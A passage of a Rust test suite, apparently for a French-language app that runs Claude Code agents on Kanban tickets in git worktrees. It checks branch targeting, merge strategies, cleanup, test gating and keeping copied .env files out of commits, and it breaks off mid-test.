async fn a_project_no_account_serves_makes_no_agent_and_its_board_says_why() {
    let h = harness("tk-no-account");
    let (p, _r) = h.project(false).await;
    principal_reserved_to(&h, &["ailleurs"]);
    assert_eq!(h.core.settings.read().accounts[0].projects, ["ailleurs"]);
    // A new agent is refused, with the way out, and nothing is made for it.
    let e = h.core.create_agent(&p.id, None).await.unwrap_err();
    assert_eq!(
        e.to_string(),
        format!(
            "Aucun compte Claude Code actif ne sert le projet « {} » : coche-le sous « Réservé aux projets » d’un compte Claude Code actif, dans Réglages › Comptes et harness.",
            p.name
        )
    );
    assert!(h.core.project_agents(&p.id).is_empty());
    // Its tickets wait, and the window is told why, once.
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.core.schedule_now().await;
    h.wait_board_idle().await;
    let waiting = h.ticket(&t.id);
    assert_eq!(
        (waiting.column, waiting.agent_id, waiting.blocked),
        (Column::Todo, None, None)
    );
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    let none = "Aucun compte Claude Code pour ce projet — aucun ticket ne démarre";
    assert_eq!(board_issues(&h, &p.id), [Some(none.to_string())]);
    // Nor is it launched by hand: it would start later on its own, autopilot or not.
    let e = h.core.ticket_start(&t.id).unwrap_err();
    assert!(
        e.to_string()
            .starts_with("Aucun compte Claude Code actif ne sert le projet"),
        "{e}"
    );
    assert!(!h.ticket(&t.id).forced);
    // The project ticked as well: the ticket starts on Principal.
    principal_reserved_to(&h, &["ailleurs", &p.id]);
    h.wait_ticket(&t.id, "started once an account serves its project", |t| {
        t.column == Column::Review
    })
    .await;
    assert_eq!(h.agent_of(&t.id).account, "principal");
    assert_eq!(board_issues(&h, &p.id), [Some(none.to_string()), None]);
}

#[tokio::test]
async fn a_target_branch_made_again_starts_the_queue_at_the_next_git_refresh() {
    let h = harness("tk-target-back");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.target = "release".into());
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    assert!(h.core.board_issues.lock().contains_key(&p.id));
    // The branch made again (no board event): the project's git refresh looks again.
    git(&r, &["branch", "release"]);
    h.core.compute_git(&p.id).await;
    h.wait_ticket(&t.id, "started from its target", |t| {
        t.column == Column::Review
    })
    .await;
    assert!(!h.core.board_issues.lock().contains_key(&p.id));
    assert_eq!(
        h.agent_of(&t.id).worktree.unwrap().base_branch.as_str(),
        "release"
    );
}

#[tokio::test]
async fn a_board_with_nothing_left_to_start_still_drops_its_issue_once_its_target_is_back() {
    let h = harness("tk-target-idle");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.target = "disparue".into());
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert!(h.core.board_issues.lock().contains_key(&p.id));
    // Nothing waits any more; the branch comes back.
    h.core.ticket_delete(&t.id).await.unwrap();
    h.wait_board_idle().await;
    git(&r, &["branch", "disparue"]);
    h.core.compute_git(&p.id).await;
    // The issue leaves the map before the window is told (the event goes out once the lock is
    // released): wait for both, or a loaded machine reads the events in between.
    h.wait("the issue gone, and the window told", |h| {
        !h.core.board_issues.lock().contains_key(&p.id)
            && board_issues(h, &p.id).last() == Some(&None)
    })
    .await;
}

#[tokio::test]
async fn a_board_on_a_new_repository_waits_for_its_first_commit_then_starts() {
    let h = harness("tk-unborn");
    let dir = h.dir.join("neuf");
    std::fs::create_dir_all(&dir).unwrap();
    // A folder that is not a repository yet: the project makes one, with no commit.
    let p = h
        .core
        .create_project(
            &dir.to_string_lossy(),
            "demo",
            "oklch(0.72 0.12 48)",
            false,
            None,
            true,
        )
        .await
        .unwrap();
    let branch = git(&dir, &["symbolic-ref", "--short", "HEAD"]);
    let t = h
        .core
        .ticket_create(&p.id, draft("Premier [ok]", &[], 5))
        .await
        .unwrap();
    // The branch the project is on, though it has no commit yet.
    assert_eq!(h.core.project(&p.id).unwrap().board.target, branch);
    h.wait_board_idle().await;
    let waiting = h.ticket(&t.id);
    assert_eq!((waiting.column, waiting.agent_id), (Column::Todo, None));
    let unborn = format!("{branch} n'a encore aucun commit — aucun ticket ne démarre");
    assert_eq!(board_issues(&h, &p.id), [Some(unborn.clone())]);
    // The first commit, seen by the project's git refresh: the queue starts.
    git(&dir, &["config", "user.email", "t@t"]);
    git(&dir, &["config", "user.name", "t"]);
    std::fs::write(dir.join("README.md"), "Neuf\n").unwrap();
    git(&dir, &["add", "-A"]);
    git(&dir, &["commit", "-qm", "init"]);
    h.core.compute_git(&p.id).await;
    h.wait_ticket(&t.id, "started after the first commit", |t| {
        t.column == Column::Review
    })
    .await;
    assert_eq!(board_issues(&h, &p.id), [Some(unborn), None]);
}

#[tokio::test]
async fn a_first_ticket_on_a_detached_head_asks_for_a_target() {
    let h = harness("tk-detached");
    let (p, r) = h.project(false).await;
    git(&r, &["checkout", "-q", "--detach"]);
    let e = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "Le projet n'est sur aucune branche : choisis la branche cible dans les réglages du Kanban."
    );
    // Nothing made, no number taken.
    assert!(h.core.tickets.read().is_empty());
    let board = h.core.project(&p.id).unwrap().board;
    assert_eq!((board.target.as_str(), board.next_number), ("", 1));
    // The settings still list the branches; once one is chosen, the ticket is made.
    assert_eq!(h.core.git_branches(&p.id).await.unwrap(), ["main"]);
    h.set_board(&p.id, |s| {
        s.target = "main".into();
        s.autopilot = false;
    });
    let t = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    assert_eq!(t.key, "DEM-1");
    assert_eq!(h.core.project(&p.id).unwrap().board.target, "main");
}

#[tokio::test]
async fn a_board_saved_without_a_target_takes_the_projects_branch_for_good() {
    let h = harness("tk-target-fixed");
    let (p, r) = h.project(false).await;
    // Saved by an earlier version, its first ticket made on a branch-less HEAD.
    h.core.tickets.write().push(Ticket {
        id: "t1".into(),
        project_id: p.id.clone(),
        key: "DEM-1".into(),
        title: "Ancien [ok]".into(),
        criteria: vec![Criterion {
            text: "Un".into(),
            ..Default::default()
        }],
        max_loops: 5,
        ..Default::default()
    });
    h.core.schedule_now().await;
    h.wait_ticket("t1", "started", |t| t.column == Column::Review)
        .await;
    // Fixed once: checking out another branch no longer moves it.
    assert_eq!(h.core.project(&p.id).unwrap().board.target, "main");
    git(&r, &["checkout", "-qb", "ailleurs"]);
    assert_eq!(h.core.project(&p.id).unwrap().board.target, "main");
    assert!(h
        .events
        .lock()
        .iter()
        .any(|e| e["type"] == "project" && e["project"]["board"]["target"] == "main"));
}

#[tokio::test]
async fn resuming_a_ticket_whose_agent_waits_for_its_quota_is_refused() {
    use chrono::TimeZone;
    let h = harness("tk-resume-quota");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Quota", &["Un"], 5))
        .await
        .unwrap();
    let a = h.agent_that_worked(&p.id).await;
    let at = chrono::Local
        .with_ymd_and_hms(2026, 10, 3, 15, 7, 0)
        .unwrap()
        .timestamp_millis();
    h.core.agent(&a).unwrap().lock().meta.resume_at = Some(at);
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some(a.clone());
            t.blocked = Some("Interrompu".into());
            Ok(())
        })
        .unwrap();
    // A message now would meet the limit again: its automatic resume takes it up.
    let e = h.core.ticket_resume(&t.id).await.unwrap_err();
    assert_eq!(format!("{e:#}"), "En attente du quota — reprise à 15:07");
    assert_eq!(h.ticket(&t.id).blocked.as_deref(), Some("Interrompu"));
    assert_eq!(user_texts(&h.core, &a), ["Bonjour"]);
    assert_eq!(h.agent(&a).resume_at, Some(at));
    assert_eq!(h.stdin_messages(&r).len(), 1);
}

// ---------- validation ----------

/// A ticket of `title` that reached "À tester", and its worktree ([ok]: in one loop).
pub(crate) async fn reviewed(h: &Harness, project_id: &str, title: &str) -> (Ticket, PathBuf) {
    let t = h
        .core
        .ticket_create(project_id, draft(title, &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    (h.ticket(&t.id), h.worktree_of(&t.id))
}

/// The ticket's branch still exists in `repo`.
fn has_branch(repo: &Path, branch: &str) -> bool {
    std::process::Command::new("git")
        .arg("-C")
        .arg(repo)
        .args([
            "rev-parse",
            "--verify",
            "-q",
            &format!("refs/heads/{branch}"),
        ])
        .status()
        .unwrap()
        .success()
}

#[tokio::test]
async fn validating_squashes_the_ticket_into_the_projects_branch_with_a_generated_message() {
    let h = harness("tk-squash");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Done, "{:?}", t.blocked);
    assert_eq!(t.outcome.as_deref(), Some("⤵ Mergé dans main · squash"));
    assert!(t.done_at.is_some() && t.cost > 0.0);
    // Written in the language of the texts for Claude as well (French here, as the interface).
    assert_eq!(t.outcome_claude, t.outcome);
    assert_eq!(t.step, None);
    assert_eq!(
        std::fs::read_to_string(r.join("dem-1.txt")).unwrap(),
        "Boucle 1\n"
    );
    assert_eq!(
        git(&r, &["log", "-1", "--format=%s"]),
        "feat: travail du faux claude [DEM-1]"
    );
    assert_eq!(git(&r, &["rev-list", "--count", "HEAD"]), "2");
    // Cleaned up: its agent archived, its worktree and its branch gone.
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(!wt.exists());
    assert!(!has_branch(&r, "ticket/dem-1"));
    assert!(
        h.alerts().iter().all(|a| !a.contains("bloqué")),
        "{:?}",
        h.alerts()
    );
}

#[tokio::test]
async fn a_finished_ticket_costs_what_all_its_agents_cost() {
    let h = harness("tk-cost-all-agents");
    let (p, _) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let current = t.agent_id.clone().unwrap();
    // An earlier agent of the ticket, archived when another one took it over: "À tester" added up
    // both, so "Terminé" must not say less.
    let first = h
        .core
        .create_agent_with(
            &p.id,
            AgentOptions {
                ticket_id: Some(t.id.clone()),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .meta
        .id;
    h.core.agent(&first).unwrap().lock().meta.cost = 1.0;
    h.core.archive_agent(&first, true).await.unwrap();
    // An agent of another ticket is no part of it.
    let other = h
        .core
        .create_agent_with(
            &p.id,
            AgentOptions {
                ticket_id: Some("another-ticket".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .meta
        .id;
    h.core.agent(&other).unwrap().lock().meta.cost = 40.0;
    let own = h.agent(&current).cost;
    assert!(own > 0.0);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Done, "{:?}", t.blocked);
    assert!((t.cost - (own + 1.0)).abs() < 1e-9, "{} vs {}", t.cost, own);
}

#[tokio::test]
async fn a_merged_tickets_worktree_goes_even_while_its_agent_takes_its_time_to_stop() {
    let h = harness("tk-cleanup-linger");
    let (p, r) = h.project(false).await;
    // Its process lasts a while once its input is closed, and something still holds it (a
    // request in flight): the archive alone leaves it running, and on Windows holding the folder.
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok] [tenace]").await;
    let aid = t.agent_id.clone().unwrap();
    let held = h.core.agent(&aid).unwrap().lock().proc.clone().unwrap();
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Done, "{:?}", t.blocked);
    assert!(!wt.exists(), "{}", wt.display());
    assert!(!has_branch(&r, "ticket/dem-1"));
    // Stopped for good, with all it started.
    assert!(!held.is_alive());
}

#[tokio::test]
async fn a_merged_tickets_worktree_that_cannot_be_removed_is_said_kept() {
    let h = harness("tk-cleanup-kept");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // Locked: git keeps it registered, and its branch with it.
    git(&r, &["worktree", "lock", &wt.to_string_lossy()]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    // Merged all the same: done, and the card says what is left.
    assert_eq!(
        (t.column, t.outcome.as_deref()),
        (
            Column::Done,
            Some("⤵ Mergé dans main · squash · worktree gardé")
        ),
        "{:?}",
        t.blocked
    );
    assert!(has_branch(&r, "ticket/dem-1"));
    // Both languages of it say so (the same here).
    assert_eq!(t.outcome_claude, t.outcome);
    assert!(h.events.lock().iter().any(|e| e["type"] == "ticket"
        && e["ticket"]["outcome"] == "⤵ Mergé dans main · squash · worktree gardé"));
}

#[tokio::test]
async fn validating_merges_into_a_branch_checked_out_nowhere_through_a_temporary_worktree() {
    let h = harness("tk-merge-temp");
    let (p, r) = h.project(false).await;
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| {
        s.target = "release".into();
        s.strategy = "merge".into();
        s.cleanup = false;
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // Left behind, registered, by a validation the app's stop cut: it holds the target.
    let stale = r.join(".claude").join("worktrees").join(".merge-dem-1");
    git(
        &r,
        &["worktree", "add", "-q", &stale.to_string_lossy(), "release"],
    );
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        t.outcome.as_deref(),
        Some("⤵ Mergé dans release · merge commit"),
        "{:?}",
        t.blocked
    );
    assert_eq!(git(&r, &["show", "release:dem-1.txt"]), "Boucle 1");
    assert_eq!(
        git(&r, &["rev-list", "--count", "--merges", "release"]),
        "1"
    );
    assert!(!r.join("dem-1.txt").exists() && !stale.exists());
    assert!(!git(&r, &["worktree", "list"]).contains(".merge-dem-1"));
    // "Supprimer le worktree" off: the worktree and the branch stay.
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn a_ticket_of_a_project_with_its_own_worktrees_folder_works_and_merges_out_of_the_repository(
) {
    let h = harness("tk-own-folder");
    let (p, r) = h.project(false).await;
    h.core
        .update_project(Project {
            worktree_dir: "../repo-wt".into(),
            ticket_branch_prefix: "gg/".into(),
            ..p.clone()
        })
        .unwrap();
    let beside = r.parent().unwrap().join("repo-wt");
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| {
        s.target = "release".into();
        s.strategy = "merge".into();
        s.cleanup = false;
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    assert_eq!(wt.parent(), Some(beside.as_path()));
    assert_eq!(h.agent_of(&t.id).worktree.unwrap().branch, "gg/dem-1");
    // Left behind, registered, by a validation the app's stop cut, in the project's folder of
    // worktrees: it holds the target.
    let stale = beside.join(".merge-dem-1");
    git(
        &r,
        &["worktree", "add", "-q", &stale.to_string_lossy(), "release"],
    );
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        t.outcome.as_deref(),
        Some("⤵ Mergé dans release · merge commit"),
        "{:?}",
        t.blocked
    );
    assert_eq!(git(&r, &["show", "release:dem-1.txt"]), "Boucle 1");
    assert!(!stale.exists());
    assert!(!git(&r, &["worktree", "list"]).contains(".merge-dem-1"));
    // Its temporary worktree was not in the repository either.
    assert!(!r.join(".claude").exists());
    assert!(has_branch(&r, "gg/dem-1"));
}

#[tokio::test]
async fn validating_by_rebase_keeps_the_history_straight() {
    let h = harness("tk-rebase");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.strategy = "rebase".into());
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    std::fs::write(r.join("autre.txt"), "main avance\n").unwrap();
    git(&r, &["add", "autre.txt"]);
    git(&r, &["commit", "-qm", "main avance"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).outcome.as_deref(),
        Some("⤵ Mergé dans main · rebase"),
        "{:?}",
        h.ticket(&t.id).blocked
    );
    assert_eq!(git(&r, &["rev-list", "--count", "--merges", "main"]), "0");
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "3");
    assert!(r.join("dem-1.txt").exists() && r.join("autre.txt").exists());
}

#[tokio::test]
async fn a_merge_is_refused_on_a_project_folder_with_uncommitted_changes() {
    let h = harness("tk-dirty");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    std::fs::write(r.join("src").join("app.ts"), "const a = 99; // en cours\n").unwrap();
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!((t.column, t.step.clone()), (Column::Review, None));
    assert_eq!(
        t.blocked.as_deref(),
        Some("Le dossier du projet a des modifications non commitées sur main")
    );
    assert!(h.alerts().iter().any(|x| x.ends_with(
        "DEM-1 bloqué : Le dossier du projet a des modifications non commitées sur main"
    )));
    assert_eq!(
        std::fs::read_to_string(r.join("src").join("app.ts")).unwrap(),
        "const a = 99; // en cours\n"
    );
    // "Réessayer" once the folder is clean: the validation goes through.
    git(&r, &["checkout", "--", "src/app.ts"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!((t.column, t.blocked.as_deref()), (Column::Done, None));
    assert_eq!(
        git(&r, &["log", "-1", "--format=%s"]),
        "feat: travail du faux claude [DEM-1]"
    );
}

#[tokio::test]
async fn a_merge_is_refused_into_a_branch_an_agent_works_on() {
    let h = harness("tk-target-busy");
    let (p, _) = h.project(true).await;
    let other = h.core.create_agent(&p.id, None).await.unwrap();
    let branch = other.meta.worktree.clone().unwrap().branch;
    h.set_board(&p.id, |s| s.target = branch.clone());
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).blocked,
        Some(format!(
            "{branch} est extraite dans le worktree de {}",
            other.meta.name
        ))
    );
}

#[tokio::test]
async fn failing_tests_send_the_ticket_back_to_its_agent_with_their_last_lines() {
    let h = harness("tk-tests-fail");
    let (p, _) = h.project(false).await;
    let cmd = "node -e \"console.log('1 test en échec'); process.exit(3)\"";
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = cmd.into();
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    h.wait_sent(&wt, &format!("Les tests (`{cmd}`) échouent :"))
        .await;
    assert!(h.last_sent(&wt).contains("1 test en échec"));
    assert_ne!(h.ticket(&t.id).column, Column::Done);
    // Its agent answers with its report: back to test, from loop 1, its second loop all the same.
    h.wait_ticket(&t.id, "to test again", |t| {
        t.column == Column::Review && t.iteration == 1 && t.loops == 2
    })
    .await;
}

#[tokio::test]
async fn passing_tests_let_the_validation_go_on_with_the_ports_exported() {
    let h = harness("tk-tests-pass");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = "node -e \"process.exit(process.env.ESCOUADE_PORT_BASE ? 0 : 4)\"".into();
        s.conventional = false;
    });
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).column,
        Column::Done,
        "{:?}",
        h.ticket(&t.id).blocked
    );
    // Without "Message de commit généré": the key and the title.
    assert_eq!(git(&r, &["log", "-1", "--format=%s"]), "DEM-1 Fichier [ok]");
}

#[tokio::test]
async fn a_haiku_answer_out_of_form_gives_the_titles_message() {
    let h = harness("tk-commit-fallback");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok] [message-libre]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        git(&r, &["log", "-1", "--format=%s"]),
        "feat: Fichier [ok] [message-libre] [DEM-1]",
        "{:?}",
        h.ticket(&t.id).blocked
    );
}

#[tokio::test]
async fn the_env_files_copied_into_the_worktree_never_reach_a_commit() {
    let h = harness("tk-env");
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    assert!(wt.join(".env").exists());
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).column,
        Column::Done,
        "{:?}",
        h.ticket(&t.id).blocked
    );
    assert_eq!(
        git(&r, &["ls-tree", "-r", "--name-only", "HEAD"]),
        "dem-1.txt\nsrc/app.ts"
    );
}

#[tokio::test]
async fn an_env_file_the_agent_made_is_committed_but_a_copied_one_it_staged_is_not() {
    let h = harness("tk-env-own");
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // The agent's own example file, and the copied one it forced into the index (not committed).
    std::fs::write(wt.join(".env.example"), "SECRET=\n").unwrap();
    git(&wt, &["add", "-f", ".env"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).column,
        Column::Done,
        "{:?}",
        h.ticket(&t.id).blocked
    );
    assert_eq!(
        git(&r, &["ls-tree", "-r", "--name-only", "HEAD"]),
        ".env.example\ndem-1.txt\nsrc/app.ts"
    );
    assert_eq!(
        std::fs::read_to_string(r.join(".env")).unwrap(),
        "SECRET=1\n"
    );
}

#[tokio::test]
async fn a_copied_file_the_agent_committed_stops_the_merge() {
    let h = harness("tk-env-committed");
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    // Merged through a temporary worktree, where nothing else would stop the file.
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| s.target = "release".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok] [commite]").await;
    // The agent committed its work, the copied .env with it.
    assert!(git(&wt, &["ls-tree", "-r", "--name-only", "HEAD"]).contains(".env"));
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!((t.column, t.step.clone()), (Column::Review, None));
    assert_eq!(
        t.blocked.as_deref(),
        Some(".env copié du projet est commité dans la branche")
    );
    assert!(h
        .alerts()
        .iter()
        .any(|x| x.ends_with("DEM-1 bloqué : .env copié du projet est commité dans la branche")));
    // Nothing reached the target.
    assert_eq!(git(&r, &["rev-list", "--count", "release"]), "1");
    assert_eq!(
        git(&r, &["ls-tree", "-r", "--name-only", "release"]),
        "src/app.ts"
    );
}

#[tokio::test]
async fn a_worktree_left_with_unresolved_conflicts_is_not_committed() {
    let h = harness("tk-unmerged");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // A merge of main the agent left half done.
    std::fs::write(wt.join("src").join("app.ts"), "const a = 2;\n").unwrap();
    git(&wt, &["commit", "-qam", "agent"]);
    commit_change(&r, "const a = 3;\n", "main change");
    let merge = crate::proc::output_in_files(
        std::process::Command::new("git")
            .arg("-C")
            .arg(&wt)
            .args(["merge", "main"]),
    )
    .unwrap();
    assert!(!merge.status.success());
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!((t.column, t.step.clone()), (Column::Review, None));
    assert_eq!(
        t.blocked.as_deref(),
        Some("Conflits non résolus dans le worktree sur : src/app.ts")
    );
    // Nothing committed with the markers, nothing merged.
    assert_eq!(git(&wt, &["log", "-1", "--format=%s"]), "agent");
    assert_eq!(
        git(&wt, &["diff", "--name-only", "--diff-filter=U"]),
        "src/app.ts"
    );
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "2");
}

#[tokio::test]
async fn a_ticket_with_nothing_to_merge_is_done_without_a_change() {
    let h = harness("tk-nothing");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Rien à changer [ok] [rien]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.outcome.as_deref(), t.blocked.as_deref()),
        (Column::Done, Some("∅ Aucune modification"), None)
    );
    assert!(t.done_at.is_some() && t.step.is_none());
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
    // Cleaned up as after a merge: its agent archived, its worktree and its empty branch gone.
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(!wt.exists());
    assert!(!has_branch(&r, "ticket/dem-1"));
    // A change made and then taken back is no change either.
    let (u, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    std::fs::remove_file(wt.join("dem-2.txt")).unwrap();
    h.set_board(&p.id, |s| s.cleanup = false);
    h.core.ticket_approve(&u.id).await.unwrap();
    let u = h.ticket(&u.id);
    assert_eq!(
        (u.column, u.outcome.as_deref()),
        (Column::Done, Some("∅ Aucune modification"))
    );
    // Without the cleanup, its worktree stays.
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-2"));
}

/// Commits all that is in `dir`, new files too.
pub(crate) fn commit_all(dir: &Path, msg: &str) {
    git(dir, &["add", "-A"]);
    git(
        dir,
        &[
            "-c",
            "user.email=t@t",
            "-c",
            "user.name=t",
            "commit",
            "-qm",
            msg,
        ],
    );
}

/// The chef's merge by hand (ESC-70): the ticket's branch committed in its worktree `wt`, then
/// squashed into the branch checked out in the project's folder `r`.
pub(crate) fn squash_by_hand(r: &Path, wt: &Path, branch: &str) {
    commit_all(wt, "travail de l'agent");
    git(r, &["merge", "-q", "--squash", branch]);
    commit_all(r, "squash à la main");
}

/// Tests that fail whenever they run: an approval that runs them sends the ticket back.
const FAILING_TESTS: &str = "node -e \"process.exit(3)\"";

#[tokio::test]
async fn a_ticket_squashed_by_hand_into_its_target_is_done_without_a_commit() {
    let h = harness("tk-already-in");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = FAILING_TESTS.into();
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    squash_by_hand(&r, &wt, "ticket/dem-1");
    let head = git(&r, &["rev-parse", "main"]);
    let sent = h.stdin_messages(&wt).len();
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.outcome.as_deref(), t.blocked.as_deref()),
        (Column::Done, Some("✓ Déjà dans main"), None)
    );
    assert_eq!(t.outcome_claude, t.outcome);
    assert!(t.done_at.is_some() && t.step.is_none() && t.outcome_commit.is_none());
    // No commit on the target, empty or not, and nothing in the project's folder left to commit.
    assert_eq!(git(&r, &["rev-parse", "main"]), head);
    assert_eq!(git(&r, &["status", "--porcelain"]), "");
    // No tests, no word to its agent: cleaned up as after a merge.
    assert_eq!(h.stdin_messages(&wt).len(), sent);
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(!wt.exists());
    assert!(!has_branch(&r, "ticket/dem-1"));
    assert!(
        h.alerts().iter().all(|a| !a.contains("bloqué")),
        "{:?}",
        h.alerts()
    );
}

/// A CHANGELOG in the project, its ticket's line written by the agent in its worktree and
/// committed with its work, squashed into main by hand, then main gone on: a line just above the
/// ticket's and a change elsewhere. A merge of the branch would conflict on the CHANGELOG.
async fn behind_squashed(h: &Harness, project_id: &str, r: &Path) -> (Ticket, PathBuf) {
    std::fs::write(r.join("CHANGELOG.md"), "# CL\n\n## Non publié\n\n- a\n").unwrap();
    commit_all(r, "changelog");
    let (t, wt) = reviewed(h, project_id, "Fichier [ok]").await;
    std::fs::write(
        wt.join("CHANGELOG.md"),
        "# CL\n\n## Non publié\n\n- X\n- a\n",
    )
    .unwrap();
    squash_by_hand(r, &wt, "ticket/dem-1");
    std::fs::write(
        r.join("CHANGELOG.md"),
        "# CL\n\n## Non publié\n\n- Y\n- X\n- a\n",
    )
    .unwrap();
    commit_all(r, "une autre entrée");
    commit_change(r, "const a = 2;\n", "main avance");
    (t, wt)
}

#[tokio::test]
async fn a_ticket_behind_its_target_whose_work_is_in_it_is_done_without_its_agent() {
    let h = harness("tk-already-in-behind");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = FAILING_TESTS.into();
        s.cleanup = false;
    });
    let (t, wt) = behind_squashed(&h, &p.id, &r).await;
    assert_eq!(
        git(&wt, &["rev-list", "--count", "ticket/dem-1..main"]),
        "3"
    );
    let head = git(&r, &["rev-parse", "main"]);
    let sent = h.stdin_messages(&wt).len();
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (
            t.column,
            t.outcome.as_deref(),
            t.blocked.as_deref(),
            t.conflict
        ),
        (Column::Done, Some("✓ Déjà dans main"), None, false)
    );
    assert_eq!(git(&r, &["rev-parse", "main"]), head);
    // Neither tests nor a merge of main asked of its agent: not a word.
    assert_eq!(h.stdin_messages(&wt).len(), sent);
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    // Without "Supprimer le worktree", it stays, as after a merge.
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn a_ticket_behind_its_target_that_still_brings_something_goes_the_usual_way() {
    let h = harness("tk-already-in-more");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = FAILING_TESTS.into();
    });
    let (t, wt) = behind_squashed(&h, &p.id, &r).await;
    // Something new since the squash: committed, or left in the worktree.
    std::fs::write(wt.join("neuf.txt"), "neuf\n").unwrap();
    commit_all(&wt, "du neuf");
    h.core.ticket_approve(&t.id).await.unwrap();
    // Its tests run, and fail: the ticket goes back to its agent, as before.
